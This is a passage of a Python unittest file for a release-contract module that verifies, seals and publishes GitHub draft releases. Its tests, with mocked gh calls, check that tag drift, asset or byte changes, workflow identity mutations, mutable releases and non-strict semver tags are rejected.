            with self.assertRaisesRegex(self.contract.ReleaseContractError, "already exists"):
                self.prepare(self.root / "download", body, self.root / "seal")

    def test_prepare_rejects_each_workflow_identity_mutation(self) -> None:
        mutations = (
            {"repository": "other/core"},
            {"tag": "v1.2.4"},
            {"source_sha": "b" * 40},
            {"workflow_sha": "b" * 40},
            {"run_id": self.run_id + 1},
            {"creator_run_attempt": self.run_attempt + 1},
        )
        for index, mutation in enumerate(mutations):
            draft = self.release(body=self.body_with(**mutation))
            responses = [self.list_result(draft), self.list_result(draft), self.object_result(draft)]
            seal = self.root / f"identity-{index}.json"
            with self.subTest(mutation=mutation), mock.patch.object(
                self.contract, "_run_gh", side_effect=responses
            ), self.assertRaises(self.contract.ReleaseContractError):
                self.prepare(self.root / f"download-{index}", self.root / f"body-{index}", seal)
            self.assertFalse(seal.exists())

    def test_prepare_rejects_asset_or_download_mutation_without_seal(self) -> None:
        changed_assets = [dict(asset) for asset in self.assets()]
        changed_assets[0]["digest"] = f"sha256:{'b' * 64}"
        draft = self.release(body=self.body(1), assets=changed_assets)
        responses = [self.list_result(draft), self.list_result(draft), self.object_result(draft)]
        seal = self.root / "asset-mutation.json"
        with mock.patch.object(self.contract, "_run_gh", side_effect=responses), self.assertRaises(
            self.contract.ReleaseContractError
        ):
            self.prepare(self.root / "asset-download", self.root / "asset-body", seal, 2)
        self.assertFalse(seal.exists())
        draft = self.release(body=self.body(1))
        responses = [self.list_result(draft), self.list_result(draft), self.object_result(draft)]
        with mock.patch.object(self.contract, "_run_gh", side_effect=responses), mock.patch.object(
            self.contract, "_run_gh_bytes", return_value=self.bytes_result(b"mutated")
        ), self.assertRaises(self.contract.ReleaseContractError):
            self.prepare(self.root / "byte-download", self.root / "byte-body", seal, 2)
        self.assertFalse(seal.exists())

    def test_new_draft_capture_downloads_assets_by_id_and_seals_identity(self) -> None:
        draft = self.release()
        responses = [self.list_result(draft), self.object_result(draft)]
        downloaded = self.root / "downloaded"
        seal_path = self.root / "release-seal.json"
        with mock.patch.object(self.contract, "_run_gh", side_effect=responses), mock.patch.object(
            self.contract, "_run_gh_bytes", side_effect=self.download
        ) as download:
            seal = self.capture(downloaded, seal_path)
        self.assertEqual(seal["release"]["id"], 7)
        self.assertEqual(seal["workflow"], self.identity())
        self.assertEqual(self.contract.verify_bundle(downloaded), self.contract.verify_bundle(self.bundle))
        self.assertEqual(len(download.call_args_list), 2)
        self.assertEqual(json.loads(seal_path.read_text(encoding="utf-8")), seal)

    def test_created_draft_retries_only_missing_list_before_sealing(self) -> None:
        draft = self.release()
        responses = [self.list_result(), self.list_result(),
                     self.list_result(draft), self.object_result(draft)]
        with mock.patch.object(self.contract, "_run_gh", side_effect=responses), \
                mock.patch.object(self.contract.time, "sleep") as sleep, \
                mock.patch.object(self.contract, "_run_gh_bytes", side_effect=self.download):
            seal = self.capture(self.root / "delayed-download", self.root / "delayed-seal")
        self.assertEqual(seal["release"]["id"], 7)
        self.assertEqual(sleep.call_args_list, [mock.call(1), mock.call(2)])

    def test_created_draft_absence_exhausts_bound_without_seal_or_download(self) -> None:
        destination, seal = self.root / "absent-download", self.root / "absent-seal"
        with mock.patch.object(self.contract, "_run_gh", return_value=self.list_result()) as run, \
                mock.patch.object(self.contract.time, "sleep") as sleep, \
                mock.patch.object(self.contract, "_run_gh_bytes") as download:
            with self.assertRaisesRegex(self.contract.ReleaseContractError, "six release list"):
                self.capture(destination, seal)
        self.assertEqual(run.call_count, 6)
        self.assertEqual(sleep.call_args_list, [mock.call(delay) for delay in (1, 2, 4, 8, 16)])
        download.assert_not_called()
        self.assertFalse(destination.exists())
        self.assertFalse(seal.exists())

    def test_created_draft_conflicts_and_api_errors_never_retry(self) -> None:
        draft = self.release()
        cases = (
            [self.list_result(draft, self.release(release_id=8))],
            [self.result(1, stderr="HTTP 403")],
            [self.result(0, stdout='{"malformed": true}')],
            [self.list_result(draft), self.object_result(self.release(release_id=8))],
            [self.list_result(self.release(draft=False)),
             self.object_result(self.release(draft=False))],
        )
        for responses in cases:
            with self.subTest(responses=responses), \
                    mock.patch.object(self.contract, "_run_gh", side_effect=responses), \
                    mock.patch.object(self.contract.time, "sleep") as sleep, \
                    mock.patch.object(self.contract, "_run_gh_bytes") as download:
                with self.assertRaises(self.contract.ReleaseContractError):
                    self.capture(self.root / "conflict-download", self.root / "conflict-seal")
                sleep.assert_not_called()
                download.assert_not_called()

    def test_changed_release_id_or_update_timestamp_rejects_publication(self) -> None:
        draft = self.release()
        seal_path = self.write_seal(draft)
        variants = (
            self.release(release_id=8),
            self.release(updated_at="2026-08-31T12:00:09Z"),
        )
        for current in variants:
            responses = [self.tag_result(), self.list_result(current), self.object_result(current)]
            with self.subTest(current=current), mock.patch.object(
                self.contract, "_run_gh", side_effect=responses
            ):
                with self.assertRaisesRegex(self.contract.ReleaseContractError, "changed"):
                    self.publish(seal_path)

    def test_asset_replacement_extra_and_missing_assets_reject_publication(self) -> None:
        draft = self.release()
        seal_path = self.write_seal(draft)
        replacement = [dict(asset) for asset in self.assets()]
        replacement[0]["id"] = 999
        variants = (
            self.release(assets=replacement),
            self.release(assets=self.assets() + [self.asset("SHA256SUMS", 999)]),
            self.release(assets=self.assets()[:1]),
        )
        for current in variants:
            responses = [self.tag_result(), self.list_result(current), self.object_result(current)]
            with self.subTest(assets=current["assets"]), mock.patch.object(
                self.contract, "_run_gh", side_effect=responses
            ):
                with self.assertRaises(self.contract.ReleaseContractError):
                    self.publish(seal_path)

    def test_tag_source_drift_rejects_before_release_lookup(self) -> None:
        seal_path = self.write_seal(self.release())
        moved = self.result(
            0, stdout=json.dumps({"object": {"type": "commit", "sha": "b" * 40}})
        )
        with mock.patch.object(self.contract, "_run_gh", return_value=moved) as run:
            with self.assertRaisesRegex(self.contract.ReleaseContractError, "does not peel"):
                self.publish(seal_path)
        self.assertEqual(len(run.call_args_list), 1)

    def test_publication_revalidates_bytes_then_patches_exact_release_id(self) -> None:
        draft = self.release()
        published = self.release(draft=False, updated_at="2026-08-31T12:00:04Z")
        seal_path = self.write_seal(draft)
        responses = self.publish_responses(draft, published)
        with mock.patch.object(self.contract, "_run_gh", side_effect=responses) as run, mock.patch.object(
            self.contract, "_run_gh_bytes", side_effect=self.download
        ) as download:
            final = self.publish(seal_path)
        patch = run.call_args_list[4].args[0]
        self.assertEqual(
            patch,
            ["api", "--method", "PATCH", "repos/example/core/releases/7", "-F", "draft=false"],
        )
        self.assertEqual(final["id"], 7)
        self.assertEqual(len(download.call_args_list), 4)
        calls = [call.args[0] for call in run.call_args_list]
        tag = ["api", "repos/example/core/git/ref/tags/v1.2.3"]
        self.assertEqual(calls[0], tag)
        self.assertEqual(calls[3:6], [tag, patch, tag])

    def test_prior_attempt_seal_publishes_but_future_attempt_fails_closed(self) -> None:
        draft = self.release(body=self.body(1))
        published = self.release(
            body=self.body(1), draft=False, updated_at="2026-08-31T12:00:04Z"
        )
        with mock.patch.object(
            self.contract, "_run_gh", side_effect=self.publish_responses(draft, published)
        ), mock.patch.object(self.contract, "_run_gh_bytes", side_effect=self.download):
            self.assertEqual(self.publish(self.write_seal(draft), attempt=2)["id"], 7)
        future = self.release(body=self.body(2))
        with mock.patch.object(self.contract, "_run_gh") as run, self.assertRaises(
            self.contract.ReleaseContractError
        ):
            self.publish(self.write_seal(future), attempt=1)
        run.assert_not_called()

    def test_final_public_identity_mutation_is_rejected(self) -> None:
        draft = self.release()
        published = self.release(draft=False, updated_at="2026-08-31T12:00:04Z")
        changed = self.release(
            body=self.body_with(run_id=self.run_id + 1),
            draft=False,
            updated_at="2026-08-31T12:00:05Z",
        )
        responses = self.publish_responses(draft, published)[:-2]
        responses.extend([self.list_result(changed), self.object_result(changed)])
        with mock.patch.object(self.contract, "_run_gh", side_effect=responses), mock.patch.object(
            self.contract, "_run_gh_bytes", side_effect=self.download
        ), self.assertRaisesRegex(
            self.contract.ReleaseContractError, "may already be public"
        ) as caught:
            self.publish(self.write_seal(draft))
        self.assertIn("identity differs", str(caught.exception.__cause__))

    def test_mutable_publication_response_is_rejected(self) -> None:
        draft = self.release()
        published = self.release(
            draft=False,
            immutable=False,
            updated_at="2026-08-31T12:00:04Z",
        )
        responses = self.publish_responses(draft, published)
        with mock.patch.object(
            self.contract, "_run_gh", side_effect=responses
        ), mock.patch.object(self.contract, "_run_gh_bytes", side_effect=self.download):
            with self.assertRaisesRegex(
                self.contract.ReleaseContractError, "may already be public"
            ) as caught:
                self.contract.publish_verified_draft(
                    self.repository,
                    self.tag,
                    self.source,
                    self.source,
                    self.run_id,
                    self.run_attempt,
                    self.bundle,
                    self.write_seal(draft),
                )
        self.assertIn("not immutable", str(caught.exception.__cause__))

    def test_asset_change_after_publish_is_detected(self) -> None:
        draft = self.release()
        published = self.release(draft=False, updated_at="2026-08-31T12:00:04Z")
        changed_assets = [dict(asset) for asset in self.assets()]
        changed_assets[0]["id"] = 999
        changed = self.release(
            draft=False,
            updated_at="2026-08-31T12:00:05Z",
            assets=changed_assets,
        )
        responses = self.publish_responses(draft, published)[:-2]
        responses.extend([self.list_result(changed), self.object_result(changed)])
        with mock.patch.object(self.contract, "_run_gh", side_effect=responses), mock.patch.object(
            self.contract, "_run_gh_bytes", side_effect=self.download
        ):
            with self.assertRaisesRegex(
                self.contract.ReleaseContractError, "may already be public"
            ) as caught:
                self.publish(self.write_seal(draft))
        self.assertIn("assets", str(caught.exception.__cause__))

    def test_asset_byte_change_immediately_before_publish_blocks_patch(self) -> None:
        draft = self.release()
        responses = [self.tag_result(), self.list_result(draft), self.object_result(draft)]
        with mock.patch.object(self.contract, "_run_gh", side_effect=responses) as run, mock.patch.object(
            self.contract, "_run_gh_bytes", return_value=self.bytes_result(b"replaced")
        ):
            with self.assertRaisesRegex(self.contract.ReleaseContractError, "bound identity"):
                self.publish(self.write_seal(draft))
        self.assertEqual(len(run.call_args_list), 3)

    def test_prepublication_tag_change_blocks_patch(self) -> None:
        draft = self.release()
        seal = self.write_seal(draft)
        responses = [
            self.tag_result(),
            self.list_result(draft),
            self.object_result(draft),
            self.tag_result("b" * 40),
        ]
        with mock.patch.object(
            self.contract, "_run_gh", side_effect=responses
        ) as run, mock.patch.object(
            self.contract, "_run_gh_bytes", side_effect=self.download
        ):
            with self.assertRaises(self.contract.ReleaseContractError):
                self.publish(seal)
        self.assertFalse(any("PATCH" in call.args[0] for call in run.call_args_list))

    def test_postpublication_tag_change_reports_non_cas_race(self) -> None:
        draft = self.release()
        published = self.release(draft=False, updated_at="2026-08-31T12:00:04Z")
        responses = self.publish_responses(draft, published)[:5] + [
            self.tag_result("b" * 40)
        ]
        with mock.patch.object(
            self.contract, "_run_gh", side_effect=responses
        ) as run, mock.patch.object(
            self.contract, "_run_gh_bytes", side_effect=self.download
        ):
            with self.assertRaisesRegex(
                self.contract.ReleaseContractError, "may already be public"
            ):
                self.publish(self.write_seal(draft))
        self.assertEqual(len(run.call_args_list), len(responses))
        self.assertEqual(sum("PATCH" in call.args[0] for call in run.call_args_list), 1)

    def test_final_release_record_must_remain_immutable(self) -> None:
        draft = self.release()
        published = self.release(draft=False, updated_at="2026-08-31T12:00:04Z")
        mutable = self.release(
            draft=False,
            immutable=False,
            updated_at="2026-08-31T12:00:05Z",
        )
        responses = self.publish_responses(draft, published)[:-2]
        responses.extend([self.list_result(mutable), self.object_result(mutable)])
        with mock.patch.object(
            self.contract, "_run_gh", side_effect=responses
        ), mock.patch.object(
            self.contract, "_run_gh_bytes", side_effect=self.download
        ):
            with self.assertRaisesRegex(
                self.contract.ReleaseContractError, "may already be public"
            ) as caught:
                self.publish(self.write_seal(draft))
        self.assertIn("not immutable", str(caught.exception.__cause__))

    def test_publication_rejects_changed_workflow_seal_identity(self) -> None:
        draft = self.release()
        seal_path = self.write_seal(draft)
        seal = json.loads(seal_path.read_text(encoding="utf-8"))
        seal["workflow"]["run_id"] = self.run_id + 1
        seal_path.write_text(json.dumps(seal), encoding="utf-8")
        with mock.patch.object(self.contract, "_run_gh") as run:
            with self.assertRaisesRegex(self.contract.ReleaseContractError, "workflow identity"):
                self.publish(seal_path)
        run.assert_not_called()


class StrictSemVerTests(unittest.TestCase):
    def test_accepts_only_strict_release_tags(self) -> None:
        contract = load_contract()
        for tag in ("v0.0.0", "v1.2.3", "v10.20.30"):
            with self.subTest(tag=tag):
                self.assertEqual(contract.strict_release_version(tag), tag[1:])
        for tag in ("1.2.3", "v01.2.3", "v1.02.3", "v1.2.03", "v1.2", "v1.2.3-rc.1", "v1.2.3+meta", "v1.2.3\n"):
            with self.subTest(tag=tag), self.assertRaises(contract.ReleaseContractError):
                contract.strict_release_version(tag)


if __name__ == "__main__":
    unittest.main()
